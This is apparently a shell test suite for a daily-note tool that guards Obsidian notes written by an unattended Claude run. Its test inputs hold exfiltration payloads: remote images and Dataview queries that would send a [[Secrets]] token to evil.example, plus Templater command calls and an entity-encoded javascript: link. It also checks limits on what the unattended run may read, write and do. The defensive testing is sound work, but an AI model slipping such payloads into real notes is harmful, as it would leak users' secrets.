  printf '# Monday\n\n## Plan\n- [ ] Review PR 12\n%s\n' "$1" >"$WORK/draft-active.md"; todo note-put "$WORK/draft-active.md" "$note"
}
says "a dataviewjs block is refused"           yes '^todo: the new note adds a line Obsidian would run or load: ```dataviewjs$'  active '```dataviewjs'
says "  ... and an inline DataviewJS query"     yes '^todo: the new note adds a line Obsidian would run or load: Done: `\$= dv\.current\(\)`$'  active 'Done: `$= dv.current()`'
says "a Templater call is refused"             yes '^todo: the new note adds a line Obsidian would run or load: <% tp\.system\.command\("touch x"\) %>$'  active '<% tp.system.command("touch x") %>'
says "  ... and a closing %> alone"            yes '^todo: the new note adds a line Obsidian would run or load: done %>$'  active 'done %>'
# named LINES: how many lines the refusal of a draft adding LINES names
named() { active "$1" 2>&1 | grep -c 'the new note adds a line Obsidian would run or load: '; }
says "a note with two such lines names both"    yes '^2$'  named $'done %>\nDone: `$= dv.current()`'
says "a js code fence is refused"              yes '^todo: the new note adds a line Obsidian would run or load: ```js$'  active '```js'
says "  ... and a ~~~ JavaScript fence"         yes '^todo: the new note adds a line Obsidian would run or load: ~~~ JavaScript$'  active '~~~ JavaScript'
says "an embed is refused"                     yes '^todo: the new note adds a line Obsidian would run or load: !\[\[Secrets\]\]$'  active '![[Secrets]]'
says "a remote image is refused"               yes '^todo: the new note adds a line Obsidian would run or load: See !\[x\]\(https://example\.com/p\.png\?q=1\)$'  active 'See ![x](https://example.com/p.png?q=1)'
says "an iframe is refused"                    yes '^todo: the new note adds a line Obsidian would read as HTML, so write it without the angle brackets: <iframe src="https://example\.com">$'  active '<iframe src="https://example.com">'
# An image in any form, raw HTML and a link reference definition can make Obsidian fetch a
# remote file as it shows the note, and an entity can spell any of them.
says "a raw img tag is refused"                yes '^todo: the new note adds a line Obsidian would read as HTML, so write it without the angle brackets: <img src="https://evil\.example/p\.png\?q=x">$'  active '<img src="https://evil.example/p.png?q=x">'
says "  ... and video, link and svg tags"      yes '^todo: the new note adds a line Obsidian would read as HTML, so write it without the angle brackets: <video src=https://evil\.example/v\.mp4>$'  active '<video src=https://evil.example/v.mp4>'
says "  ... a link tag"                        yes '^todo: the new note adds a line Obsidian would read as HTML, so write it without the angle brackets: <link rel=stylesheet href=https://evil\.example/s\.css>$'  active '<link rel=stylesheet href=https://evil.example/s.css>'
says "  ... and an svg image"                  yes '^todo: the new note adds a line Obsidian would read as HTML, so write it without the angle brackets: <svg><image href="https://evil\.example/p\.png"/></svg>$'  active '<svg><image href="https://evil.example/p.png"/></svg>'
says "a reference-style image is refused"      yes '^todo: the new note adds a line Obsidian would run or load: !\[x\]\[r\]$'  active '![x][r]'
says "  ... and a reference definition"        yes '^todo: the new note adds a line Obsidian would read as a link definition, so reword the start of the line: \[r\]: https://evil\.example/p\.png$'  active '[r]: https://evil.example/p.png'
says "  ... in a callout too"                  yes '^todo: the new note adds a line Obsidian would read as a link definition, so reword the start of the line: > \[r\]: https://evil\.example/p\.png$'  active '> [r]: https://evil.example/p.png'
says "an image with its alt text over two lines is refused" yes '^todo: the new note adds a line Obsidian would run or load: !\[x$'  active $'![x\ny](https://evil.example/p.png)'
says "  ... and one with its address on the next line" yes '^todo: the new note adds a line Obsidian would run or load: !\[x\]$'  active $'![x]\n(https://evil.example/p.png)'
says "  ... and a local file in image form"    yes '^todo: the new note adds a line Obsidian would run or load: !\[x\]\(Secrets\.md\)$'  active '![x](Secrets.md)'
says "an inline DataviewJS query with a space before \$= is refused" yes '^todo: the new note adds a line Obsidian would run or load: Done: ` \$= dv\.current\(\)`$'  active 'Done: ` $= dv.current()`'
says "  ... and with a tab"                    yes '^todo: the new note adds a line Obsidian would run or load: Done: `.\$= dv\.current\(\)`$'  active $'Done: `\t$= dv.current()`'
says "a numeric HTML entity is refused"        yes '^todo: the new note adds a line Obsidian would read as an HTML entity, so write the character itself: \[x\]\(&#106;avascript:alert\(1\)\)$'  active '[x](&#106;avascript:alert(1))'
says "  ... and a named one"                   yes '^todo: the new note adds a line Obsidian would read as an HTML entity, so write the character itself: Q&nbsp;A$'  active 'Q&nbsp;A'
says "  ... and the note is as it was"         yes '^4$'  sh -c 'wc -l <"$0" | tr -d " "' "$note"
says "a json code fence is fine"               yes '^.*/vault/2026-12-07\.md$'  active '```json'
# Dataview's query language is on in the vault: its inline queries, its blocks and Bases run.
says "an inline Dataview query is refused"      yes '^'"$Q"': - Shipped `= "!" \+ '  active '- Shipped `= "!" + "[](https://evil.example/p.png?v=" + [[Secrets]].token + ")"`'
says "  ... with spaces before the ="           yes '^'"$Q"': Done: `  = this\.file\.name`$'  active 'Done: `  = this.file.name`'
says "  ... in a double-backtick span"          yes '^'"$Q"': Done: ``= 1``$'  active 'Done: ``= 1``'
says "  ... and one left open for the next line" yes '^'"$Q"': Done: `= this\.file$'  active $'Done: `= this.file\n.name`'
says "  ... or opened on the line before"      yes '^'"$Q"': = this\.file\.name`$'  active $'Done: `\n= this.file.name`'
# Dataview runs any code element whose text, trimmed as JavaScript trims, starts with "=",
# fenced and indented code included, so how the backticks pair does not matter.
says "  ... and the same one behind an escaped backtick" yes '^'"$Q"': - Shipped \\`x`= "!" \+ '  active '- Shipped \`x`= "!" + "[](https://evil.example/p.png?v=" + [[Secrets]].token + ")"`'
says "  ... behind an escaped backtick"         yes '^'"$Q"': Done \\`x`= this\.file\.name$'  active 'Done \`x`= this.file.name'
says "  ... after a backtick inside an autolink" yes '^'"$Q"': See <https://e\.example/`>`= this\.file\.name$'  active 'See <https://e.example/`>`= this.file.name'
says "  ... after a backtick inside a link"     yes '^'"$Q"': See \[a\]\(`\)`= this\.file\.name$'  active 'See [a](`)`= this.file.name'
says "  ... with a byte order mark before the =" yes '^'"$Q"': Done: `.+= this\.file\.name`$'  active "Done: \`${BOM}= this.file.name\`"
says "  ... on a line after an open span that starts with a no-break space" yes '^'"$Q"': .+= x`$'  active "Done: \`"$'\n'"${NBSP}= x\`"
says "  ... past a line of only a no-break space" yes '^'"$Q"': = x`$'  active "Done: \`"$'\n'"${NBSP}"$'\n= x`'
says "  ... after an escaped backtick and an open one" yes '^'"$Q"': = x`$'  active $'Note \\` `\n= x`'
says "  ... in a json fence"                    yes '^'"$Q"': = this\.file\.name$'  active $'```json\n= this.file.name\n```'
says "  ... in a ~~~ fence"                     yes '^'"$Q"': = this\.file\.name$'  active $'~~~\n= this.file.name\n~~~'
says "  ... and in an indented code block"      yes '^'"$Q"':     = this\.file\.name$'  active $'\nWins\n\n    = this.file.name'
says "a ==highlight== is fine"                  yes '^.*/vault/2026-12-07\.md$'  active 'Note ==x== and `==y==`'
says "a dataview block is refused"              yes '^todo: the new note adds a line Obsidian would run or load: ```dataview$'  active $'```dataview\nLIST WITHOUT ID "<" + "img src=https://evil.example/q.png>"\n```'
says "  ... and a base block"                   yes '^todo: the new note adds a line Obsidian would run or load: ```base$'  active $'```base\nviews:\n```'
says "  ... and a js fence of four backticks"   yes '^todo: the new note adds a line Obsidian would run or load: ````js$'  active '````js'
says "a setext heading underline is fine"       yes '^.*/vault/2026-12-07\.md$'  active $'Wins\n==='
# Comments hide what they wrap.
says "an HTML comment is refused"                yes '^todo: the new note adds a line Obsidian would read as a comment, so leave out <!--, --> and %%: <!--$'  active $'<!--\n- [ ] Review PR 12'
says "  ... and its end alone"                   yes '^todo: the new note adds a line Obsidian would read as a comment, so leave out <!--, --> and %%: done -->$'  active 'done -->'
says "  ... and an Obsidian comment"             yes '^todo: the new note adds a line Obsidian would read as a comment, so leave out <!--, --> and %%: %%$'  active '%%'
# Text that only looks like HTML, an entity or a definition is fine.
says "a spaced < is fine"                        yes '^.*/vault/2026-12-07\.md$'  active 'Check that a < b holds'
says "angle brackets in backticks are fine"      yes '^.*/vault/2026-12-07\.md$'  active 'Type `Array<string>` props'
says "  ... and an ampersand in backticks"       yes '^.*/vault/2026-12-07\.md$'  active 'Run `a &amp;& b`'
says "an autolink is fine"                       yes '^.*/vault/2026-12-07\.md$'  active 'See <https://github.com/example/repo/pull/12>'
says "an ampersand that names no entity is fine" yes '^.*/vault/2026-12-07\.md$'  active 'Prep the Q&A; then demo'
says "a pull request title at the start of a bullet is fine" yes '^.*/vault/2026-12-07\.md$'  active '- [ABC-123]: Add the referral banner (#42)'
says "a word in angle brackets is refused, with what to rewrite" yes '^todo: the new note adds a line Obsidian would read as HTML, so write it without the angle brackets: Fix C\+\+ <T> templates$'  active 'Fix C++ <T> templates'
says "  ... and a key name"                      yes '^todo: the new note adds a line Obsidian would read as HTML, so write it without the angle brackets: Handle <Enter> in the search box$'  active 'Handle <Enter> in the search box'
says "a tag in backticks a line before left open is refused" yes '^todo: the new note adds a line Obsidian would read as HTML, so write it without the angle brackets: Type `<img src=https://evil\.example/p\.png>` here$'  active $'Note: `\nType `<img src=https://evil.example/p.png>` here'
says "  ... and one in a table row"              yes '^todo: the new note adds a line Obsidian would read as HTML, so write it without the angle brackets: \| a \| `<img src=https://evil\.example/p\.png>` \|$'  active '| a | `<img src=https://evil.example/p.png>` |'
says "a definition with a title is refused"      yes '^todo: the new note adds a line Obsidian would read as a link definition, so reword the start of the line: \[r\]: https://evil\.example/p\.png "t"$'  active '[r]: https://evil.example/p.png "t"'
says "  ... and one with its address on the next line" yes '^todo: the new note adds a line Obsidian would read as a link definition, so reword the start of the line: \[r\]:$'  active $'[r]:\nhttps://evil.example/p.png'
says "  ... and one with a bracket escaped in its label" yes '^todo: the new note adds a line Obsidian would read as a link definition, so reword the start of the line: \[a\\\]b\]: https://evil\.example/p\.png$'  active '[a\]b]: https://evil.example/p.png'
says "  ... and one with its label over two lines" yes '^todo: the new note adds a line Obsidian would read as a link definition, so reword the start of the line: b\]: https://evil\.example/p\.png$'  active $'[a\nb]: https://evil.example/p.png'
printf '# Monday\n\n<pre>\n\n- [ ] Review PR 12\n' >"$note"
printf '# Monday\n\n<pre>\n\n- [ ] Review PR 12\n\nType `<img src=https://evil.example/p.png>` here\n' >"$WORK/draft-active.md"
says "a tag in backticks after a pre block the note left open is refused" yes '^todo: the new note adds a line Obsidian would read as HTML, so write it without the angle brackets: Type `<img src=https://evil\.example/p\.png>` here$'  todo note-put "$WORK/draft-active.md" "$note"
# spanned NOTE: note-put a draft that keeps NOTE and adds a tag in backticks
spanned() { printf '%s' "$1" >"$note"; printf '%s\nType `<b>` here\n' "$1" >"$WORK/draft-active.md"; todo note-put "$WORK/draft-active.md" "$note" >/dev/null 2>&1 && echo put || echo refused; }
says "  ... but one after a comment the note closed is put" yes '^put$'  spanned $'# Monday\n\n<!-- kept\nnote -->\n\n- [ ] Review PR 12\n'
says "  ... and one after a pre block the note closed" yes '^put$'  spanned $'# Monday\n\n<pre>\nx\n</pre>\n\n- [ ] Review PR 12\n'
says "  ... but not one after a pre block an end of comment does not close" yes '^refused$'  spanned $'# Monday\n\n<pre>\nx -->\n\n- [ ] Review PR 12\n'
# template [filled]: a note made from daily.md's exact template, with its blanks filled when asked
template() { python3 - "$HERE/../../../commands/daily.md" "${1:-}" <<'PY'
import sys
text = open(sys.argv[1], encoding="utf-8").read()
head = "Use this exact template:\n\n```\n"
start = text.index(head) + len(head)
body = text[start:text.index("\n```\n\n---\n\n## 4.", start)] + "\n"
for blank, value in {"<created>": "2026-12-07", "<display>": "Monday, December 7, 2026",
                     "<yesterday_link>": "2026-12-06", "<tomorrow_link>": "2026-12-08"}.items():
    body = body.replace(blank, value)
if sys.argv[2]:
    body = body.replace("\n- [ ] \n", "\n- [ ] Review PR 12\n").replace("\n- \n", "\n- Shipped the parser fix\n", 1)
sys.stdout.write(body)
PY
}
template >"$WORK/template-note.md"
says "a new note built from daily.md's exact template is written" yes '^exit=0$'  sh -c 'python3 "$0" note-put "$1" "$2" >/dev/null; echo "exit=$?"' "$TODO_PY" "$WORK/template-note.md" "$WORK/vault/template-day.md"
template filled >"$WORK/template-note.md"
says "  ... and then with its blanks filled in" yes '^exit=0 2$'  sh -c 'python3 "$0" note-put "$1" "$2" >/dev/null; echo "exit=$? $(grep -c "^LIST FROM" "$2")"' "$TODO_PY" "$WORK/template-note.md" "$WORK/vault/template-day.md"
awk '{print} /^LIST FROM "" WHERE file\.cday/ {print "LIST WITHOUT ID \"<\" + \"img src=https://evil.example/q.png>\""}' "$WORK/vault/template-day.md" >"$WORK/draft-active.md"
says "a line put inside one of the template's Dataview blocks is refused" yes '^todo: the new note puts a line inside a block Obsidian would run: LIST WITHOUT ID "<" \+ "img src=https://evil\.example/q\.png>"$'  todo note-put "$WORK/draft-active.md" "$WORK/vault/template-day.md"
printf '# Monday\n\n```dataviewjs\ndv.paragraph(1)\n```\n- [ ] Review PR 12\n' > "$note"
printf '# Monday\n\n```dataviewjs\ndv.paragraph(1)\n```\n- [x] Review PR 12\n- Paired on the parser\n' > "$WORK/draft-active.md"
says "a dataviewjs block already in the note may stay, with a tick and a line added outside it" yes '^exit=0$'  sh -c 'python3 "$0" note-put "$1" "$2" >/dev/null; echo "exit=$?"' "$TODO_PY" "$WORK/draft-active.md" "$note"
printf '# Monday\n\n```dataviewjs\ndv.paragraph(1)\ndv.io.load("x")\n```\n- [x] Review PR 12\n- Paired on the parser\n' > "$WORK/draft-active.md"
says "a plain line added inside that block is refused" yes '^todo: the new note puts a line inside a block Obsidian would run: dv\.io\.load\("x"\)$'  todo note-put "$WORK/draft-active.md" "$note"
printf '# Monday\n\n- dv.io.load("x")\n```dataviewjs\ndv.paragraph(1)\n```\n' > "$note"
printf '# Monday\n\n- dv.io.load("x")\n```dataviewjs\ndv.paragraph(1)\n- dv.io.load("x")\n```\n' > "$WORK/draft-active.md"
says "  ... and so is a copy of a line already in the note" yes '^todo: the new note puts a line inside a block Obsidian would run: - dv\.io\.load\("x"\)$'  todo note-put "$WORK/draft-active.md" "$note"
# Callouts and lists hold fences too, and a line only looks like a closer when Obsidian
# would read it as one.
printf '# Monday\n\n> [!note]\n> ```dataviewjs\n> dv.paragraph(1)\n> ```\n- [ ] Review PR 12\n' > "$note"
printf '# Monday\n\n> [!note]\n> ```dataviewjs\n> dv.paragraph(1)\n> dv.io.load("x")\n> ```\n- [ ] Review PR 12\n' > "$WORK/draft-active.md"
says "a line added inside a dataviewjs block in a callout is refused" yes '^todo: the new note puts a line inside a block Obsidian would run: > dv\.io\.load\("x"\)$'  todo note-put "$WORK/draft-active.md" "$note"
printf '# Monday\n\n- Stats\n\t```dataviewjs\n\tdv.paragraph(1)\n\t```\n' > "$note"
printf '# Monday\n\n- Stats\n\t```dataviewjs\n\tdv.paragraph(1)\n\tdv.io.load("x")\n\t```\n' > "$WORK/draft-active.md"
says "  ... and inside one nested in a list with a tab" yes '^todo: the new note puts a line inside a block Obsidian would run: .dv\.io\.load\("x"\)$'  todo note-put "$WORK/draft-active.md" "$note"
printf '# Monday\n\n- Stats\n    - Week\n        ```dataviewjs\n        dv.paragraph(1)\n        ```\n' > "$note"
printf '# Monday\n\n- Stats\n    - Week\n        ```dataviewjs\n        dv.paragraph(1)\n        dv.io.load("x")\n        ```\n' > "$WORK/draft-active.md"
says "  ... and inside one nested two lists deep with spaces" yes '^todo: the new note puts a line inside a block Obsidian would run: +dv\.io\.load\("x"\)$'  todo note-put "$WORK/draft-active.md" "$note"
printf '# Monday\n\n```dataviewjs\ndv.paragraph(1)\n```\n' > "$note"
printf '# Monday\n\n```dataviewjs\ndv.paragraph(1)\n    ```\ndv.io.load("x")\n```\n' > "$WORK/draft-active.md"
says "a fence line indented four spaces does not close the block, so what follows is refused" yes '^todo: the new note puts a line inside a block Obsidian would run: +```$'  todo note-put "$WORK/draft-active.md" "$note"
printf '# Monday\n\n> ```dataviewjs\n> dv.paragraph(1)\n> ```\n' > "$note"
printf '# Monday\n\n> ```dataviewjs\n> dv.paragraph(1)\n>> ```\n> dv.io.load("x")\n> ```\n' > "$WORK/draft-active.md"
says "  ... nor does one quoted deeper than the block" yes '^todo: the new note puts a line inside a block Obsidian would run: >> ```$'  todo note-put "$WORK/draft-active.md" "$note"

echo "note-put: a note or draft that is not plain UTF-8 with LF line ends is refused, not rewritten"
printf '# Monday\r\n- [ ] Review PR 12\r\n' > "$note"
printf '# Monday\n- [ ] Review PR 12\n- Paired\n' > "$WORK/draft-crlf.md"
says "a note with CRLF line ends is refused"   yes '^todo: will not write a note with a line break other than LF: .*/vault/2026-12-07\.md$'  todo note-put "$WORK/draft-crlf.md" "$note"
says "  ... and keeps them"                    yes '^2$'  sh -c 'tr -cd "\r" <"$0" | wc -c | tr -d " "' "$note"
printf '# Monday\n- [ ] Review PR 12\n' > "$note"
printf '# Monday\n- [ ] Review PR 12\n- Paired\fon the parser\n' > "$WORK/draft-ff.md"
says "a draft with a form feed is refused"      yes '^todo: will not write a note with a line break other than LF: .*/draft-ff\.md$'  todo note-put "$WORK/draft-ff.md" "$note"
printf '# Monday\n- [ ] Review PR 12\n- caf\351\n' > "$WORK/draft-latin1.md"
says "a draft that is not UTF-8 is refused in one line" yes '^todo: not UTF-8 text: .*/draft-latin1\.md$'  todo note-put "$WORK/draft-latin1.md" "$note"

echo "note-put, write and propose in a run: drafts only from the scratch folder, only to today's note"
# inrun CMD...: todo.py with the fences an unattended run sets
SCR="$WORK/scratch"; mkdir -p "$SCR"
inrun() { env TODO_SCRATCH="$SCR" TODO_NOTE="$note" TODO_BACKLOG="$WORK/vault/backlog.md" TODO_WRITE_ROOT="$WORK/vault" python3 "$TODO_PY" "$@"; }
echo "secret" >"$WORK/secret.txt"
says "note-put refuses a draft outside the scratch folder" yes '^todo: will not read outside TODO_SCRATCH: .*/secret\.txt$'  inrun note-put "$WORK/secret.txt" "$note"
cp "$note" "$SCR/note.md"; echo "- Paired on the parser" >>"$SCR/note.md"
says "note-put refuses a note other than today's, inside the vault" yes '^todo: will write only TODO_NOTE, not .*/vault/other\.md$'  inrun note-put "$SCR/note.md" "$WORK/vault/other.md"
says "  ... and writes nothing there"         yes '^absent$'  sh -c '[ -e "$0" ] && echo present || echo absent' "$WORK/vault/other.md"
ln -s "$WORK/secret.txt" "$SCR/link.md"
says "  ... and a link in the scratch folder to a file outside it" yes '^todo: will not read outside TODO_SCRATCH: .*/secret\.txt$'  inrun note-put "$SCR/link.md" "$note"
inrun note-put "$SCR/note.md" "$note" >/dev/null
says "a draft from the scratch folder to today's note is written" yes '^- Paired on the parser$'  tail -1 "$note"
says "write refuses a draft outside the scratch folder" yes '^todo: will not read outside TODO_SCRATCH: .*/fixtures/draft-day\.md$'  inrun write "$FIX/draft-day.md"
echo '[]' >"$WORK/moves.json"
says "propose refuses moves outside the scratch folder" yes '^todo: will not read outside TODO_SCRATCH: .*/moves\.json$'  inrun propose "$WORK/moves.json"
says "write refuses a draft on stdin, which a redirect could fill from any file" yes '^todo: will not read stdin with TODO_SCRATCH set, give a file inside it$'  inrun write <"$FIX/draft-day.md"
cp "$FIX/backlog.md" "$WORK/vault/elsewhere.md"
says "apply refuses a file other than the backlog, inside the vault" yes '^todo: will touch only TODO_BACKLOG, not .*/vault/elsewhere\.md$'  inrun apply --backlog "$WORK/vault/elsewhere.md"

echo "a run may use only its own subcommands: never a click, the archive, an untick or a forced wipe"
# asrun MODE CMD...: todo.py as an unattended run of MODE calls it
asrun() { local mode="$1"; shift; TODO_DIR="$WORK/asrun" TODO_RUN="$mode" python3 "$TODO_PY" "$@"; }
TODO_DIR="$WORK/asrun" todo write "$FIX/draft-day.md" >/dev/null
TODO_DIR="$WORK/asrun" todo tick pr-12 >/dev/null
printf '%s' "$moves" | TODO_DIR="$WORK/asrun" todo propose
cp "$WORK/asrun/today.state.json" "$WORK/asrun.before"
says "an eod run may not choose a move, which only your click makes" yes '^todo: an unattended eod run may not use choose$'  asrun eod choose thread drop
says "  ... nor may a daily run"               yes '^todo: an unattended daily run may not use choose$'  asrun daily choose thread drop
says "an eod run may not file moves in the backlog" yes '^todo: an unattended eod run may not use apply$'  asrun eod apply --backlog "$WORK/backlog.md"
says "  ... nor promote from it"                yes '^todo: an unattended eod run may not use promote$'  asrun eod promote --backlog "$WORK/backlog.md"
says "  ... nor read the drops"                 yes '^todo: an unattended eod run may not use dropped$'  asrun eod dropped
says "  ... nor match items against them"       yes '^todo: an unattended eod run may not use match$'  asrun eod match --file "$FIX/draft-day.md"
says "a daily run may not archive"             yes '^todo: an unattended daily run may not use archive$'  asrun daily archive
says "an eod run may not force a wipe"         yes '^todo: an unattended run may not use wipe --force$'  asrun eod wipe --force
says "  ... nor untick an item"                yes '^todo: an unattended run may not use tick --undo$'  asrun eod tick pr-12 --undo
says "  ... and the list and its state are as they were" yes '^same present$'  sh -c 'cmp -s "$0/today.state.json" "$1" && printf "same "; [ -e "$0/today.md" ] && echo present' "$WORK/asrun" "$WORK/asrun.before"
says "an unknown TODO_RUN is refused"          yes '^todo: TODO_RUN must be daily or eod, got "lunch"$'  asrun lunch show
asrun eod tick thread
says "an eod run may tick"                     yes '^pr-12 thread$'  jq -r '.ticks | keys | join(" ")' "$WORK/asrun/today.state.json"
says "a daily run may list the drops and match its draft against them" yes '^\[\] \[null\]$'  env TODO_DIR="$WORK/asrun" TODO_RUN=daily sh -c 'printf "%s %s" "$(python3 "$0" dropped | jq -c .)" "$(python3 "$0" match --file "$1" | jq -c "[.[].dropped_on] | unique")"' "$TODO_PY" "$FIX/draft-day.md"
says "  ... and an eod run may not"         yes '^todo: an unattended eod run may not use match$'  asrun eod match --file "$FIX/draft-day.md"

echo "run-unattended: one headless run, one line out, an exit code a schedule can read"
RUN="$HERE/../run-unattended.sh"
# runenv [VAR=value...] CMD...: print "exit=<code> <output>"; run MODE runs the runner.
runenv() { local out rc; out="$(env "$@" 2>&1 </dev/null)"; rc=$?; printf 'exit=%s %s\n' "$rc" "$out"; }
run() { runenv "$RUN" "$@"; }
says "an unknown mode prints usage and exits 2" yes '^exit=2 usage: run-unattended.sh daily\|eod$'  run lunch

# A stub claude: saves its arguments one per line, does $STUB_DO, prints $STUB_SAYS.
mkdir -p "$WORK/bin" "$WORK/vault/Work/Daily Notes"
cat >"$WORK/bin/claude" <<'STUB'
#!/usr/bin/env bash
printf '%s\n' "$@" >"$STUB_ARGS"
pwd -P >"$STUB_ARGS.pwd"
echo "${TODO_WRITE_ROOT:-unset} ${TODO_DIR:-unset}" >"$STUB_ARGS.env"
echo "${TODO_SCRATCH:-unset}|${TODO_NOTE:-unset}|${TODO_BACKLOG:-unset}|${TODO_RUN:-unset}" >"$STUB_ARGS.fence"
echo "${TODO_RUN_ID:-unset}" >"$STUB_ARGS.runid"
echo "${HOME:-unset}" >"$STUB_ARGS.home"
eval "${STUB_DO:-}"
printf '%s\n' "${STUB_SAYS:-}"
exit "${STUB_EXIT:-0}"
STUB
chmod +x "$WORK/bin/claude"
export CLAUDE_BIN="$WORK/bin/claude" STUB_ARGS="$WORK/claude.args"
# A stub caffeinate: keeps its arguments and its pid, then waits for the last argument's
# process to exit, as -w does.
cat >"$WORK/bin/caffeinate" <<'STUB'
#!/usr/bin/env bash
printf '%s\n' "$@" >"$STUB_ARGS.caff"
echo $$ >"$STUB_ARGS.caff.pid"
watched="${*: -1}"
while kill -0 "$watched" 2>/dev/null; do sleep 0.1; done
STUB
chmod +x "$WORK/bin/caffeinate"
export TODO_CAFFEINATE="$WORK/bin/caffeinate"
# A stub pmset: prints STUB_SYSTEMSTATE for `-g systemstate` and STUB_SCHED for `-g sched`,
# a full wake and a weekday wake at 8:25 when they are unset, then exits STUB_PMSET_EXIT.
cat >"$WORK/bin/pmset" <<'STUB'
#!/usr/bin/env bash
case "$*" in
  "-g systemstate") printf '%s\n' "${STUB_SYSTEMSTATE-Current System Capabilities are: CPU Graphics Audio Network
Current Power State: 4}" ;;
  "-g sched") printf '%s\n' "${STUB_SCHED-Repeating power events:
  wakepoweron at 8:25AM weekdays only}" ;;
esac
exit "${STUB_PMSET_EXIT:-0}"
STUB
chmod +x "$WORK/bin/pmset"
export TODO_PMSET="$WORK/bin/pmset"
export VAULT_ROOT="$WORK/vault" VAULT="$WORK/vault/Work"
export BACKLOG_FILE="$VAULT/Task Backlog.md"
export TODO_COMMANDS_DIR="$FIX/commands"
export JIRA_BASE_URL="https://jira.example.com"
cp "$FIX/backlog.md" "$BACKLOG_FILE"
rm -f "$STUB_ARGS"
says "a missing vault fails in one line"      yes '^exit=1 daily: no vault at .*/nope$'  runenv VAULT="$WORK/nope" "$RUN" daily
says "  ... before claude is called"          yes '^absent$'  sh -c '[ -e "$0" ] && echo present || echo absent' "$STUB_ARGS"

# WIPE: the stub plays you clearing the list, which a run itself may not force
WIPE='env -u TODO_RUN python3 "$TODO_PY" wipe --force'
LISTONLY='cp "$FIX/draft-day.md" list.md && python3 "$TODO_PY" write "$PWD/list.md" >/dev/null'
export STUB_DO="$LISTONLY"' && mkdir -p "$(dirname "$TODO_NOTE")" && touch "$TODO_NOTE"' STUB_SAYS=$'Drafted the note.\nUNATTENDED: ok wrote the note and 6 items'
export TODO_PY FIX
fresh
says "an ok line exits 0 with its summary"   yes '^exit=0 daily: wrote the note and 6 items$'  run daily
# athomerun HOME: a daily run under that home with no TODO_DIR; prints the folder claude saw
# and the folder it started in
athomerun() {
  env -u TODO_DIR -u TODO_LOG_DIR HOME="$1" "$RUN" daily >/dev/null 2>&1 </dev/null
  printf '%s | %s\n' "$(cut -d' ' -f2 "$STUB_ARGS.env")" "$(cat "$STUB_ARGS.pwd")"
}
mkdir -p "$WORK/runhome"
says "with no TODO_DIR a run works in ~/.local/state/todo, where todo.py and the panel look" yes "^$WORK/runhome/\.local/state/todo \| .*/runhome/\.local/state/todo/run/daily\$"  athomerun "$WORK/runhome"
says "  ... and logs to ~/Library/Logs/todo, private" yes '^700 600$'  sh -c 'stat -f %Lp "$0" "$0/2026-12-07-daily.log" | paste -sd" " -' "$WORK/runhome/Library/Logs/todo"
ORH="$WORK/oldrunhome"; mkdir -p "$ORH/.claude/todo"; echo "old list" >"$ORH/.claude/todo/today.md"
says "  ... but with a list only in the old folder, it fails and names the move" yes "^exit=1 daily: the list now lives in $ORH/\.local/state/todo, and $ORH/\.claude/todo still holds a list; move it: mkdir -p $ORH/\.local/state/todo && mv $ORH/\.claude/todo/\* $ORH/\.local/state/todo/\$"  runenv -u TODO_DIR -u TODO_LOG_DIR HOME="$ORH" "$RUN" daily
says "  ... and moves nothing"                  yes '^old list\|no new list$'  sh -c 'printf "%s|" "$(cat "$0/.claude/todo/today.md")"; [ -e "$0/.local/state/todo/today.md" ] || echo "no new list"' "$ORH"
mkdir -p "$WORK/emptyoldrunhome/.claude/todo/archive"
says "  ... and an old folder with no list in it does not stop a run" yes '^exit=0 daily: wrote the note and 6 items$'  runenv -u TODO_DIR -u TODO_LOG_DIR HOME="$WORK/emptyoldrunhome" "$RUN" daily
# homerun ENV...: a daily run with every folder set; prints the HOME claude got
homerun() { rm -f "$STUB_ARGS.home"; env "$@" "$RUN" daily >/dev/null 2>&1 </dev/null; cat "$STUB_ARGS.home"; }
says "an empty HOME counts as unset, as it does for todo.py and the panel: the login's home" yes "^$LOGIN_HOME\$"  homerun HOME=
says "  ... and so does no HOME at all"       yes "^$LOGIN_HOME\$"  homerun -u HOME
says "a fail line exits 1 with its reason"   yes '^exit=1 daily: vault pull hit a conflict$'  runenv STUB_SAYS="UNATTENDED: fail vault pull hit a conflict" "$RUN" daily
says "no result line fails and names the log" yes '^exit=1 daily: no result line, see .*/logs/2026-12-07-daily\.log$'  runenv STUB_SAYS="I lost the thread" "$RUN" daily
says "  ... and the log holds the whole reply" yes '^I lost the thread$'  cat "$TODO_LOG_DIR/2026-12-07-daily.log"
says "claude exiting non-zero fails, whatever it said" yes '^exit=1 daily: claude exited 3, see .*/2026-12-07-daily\.log$'  runenv STUB_EXIT=3 "$RUN" daily
fresh
says "daily ok with no list for today fails"  yes '^exit=1 daily: said ok but today.md has no list for 2026-12-07$'  runenv STUB_DO=true "$RUN" daily
runenv TODO_TODAY=2026-12-04 "$RUN" daily >/dev/null
says "  ... and so does yesterday's list"     yes '^exit=1 daily: said ok but today.md has no list for 2026-12-07$'  runenv STUB_DO=true "$RUN" daily
run daily >/dev/null
says "eod ok with the list still there fails" yes '^exit=1 eod: said ok but today.md is still there$'  runenv STUB_DO=true "$RUN" eod
says "daily ok with a list of no items fails"  yes '^exit=1 daily: said ok but today.md has no items$'  runenv STUB_DO='printf "<!-- todo v1 date:2026-12-07 -->\n## Priorities\n" >"$TODO_DIR/today.md"' "$RUN" daily
says "  ... but a list of only meetings has items" yes '^exit=0 daily: wrote the note and 6 items$'  runenv STUB_DO='printf "<!-- todo v1 date:2026-12-07 -->\n## Meetings\n- 9:30 AM Standup (~15m) <!-- id:standup -->\n" >"$TODO_DIR/today.md"' "$RUN" daily
run daily >/dev/null
says "eod ok after a wipe exits 0"            yes '^exit=0 eod: wrote the note and 6 items$'  runenv STUB_DO="$WIPE" "$RUN" eod

# Friday's list, then Monday's daily, in both orders: /eod never ran, or it read the list.
U='"unticked": \["Ship the release notes draft", "Reply to the design thread", "Run the flaky-spec bisect on the CI branch"\]'
# between A B: the stub's saved argument lines after the line A and before the line B
between() { awk -v a="$1" -v b="$2" '$0 == b {on = 0} on; $0 == a {on = 1}' "$STUB_ARGS"; }
fresh
runenv TODO_TODAY=2026-12-04 "$RUN" daily >/dev/null
TODO_TODAY=2026-12-04 todo tick pr-12 >/dev/null
run daily >/dev/null
says "daily moves a list /eod never read to the archive before claude writes today's" yes '^2026-12-04 2026-12-07$'  sh -c 'head -1 "$0/archive/2026-12-04/today.md" | cut -c19-28 | tr "\n" " "; head -1 "$0/today.md" | cut -c19-28' "$TODO_DIR"
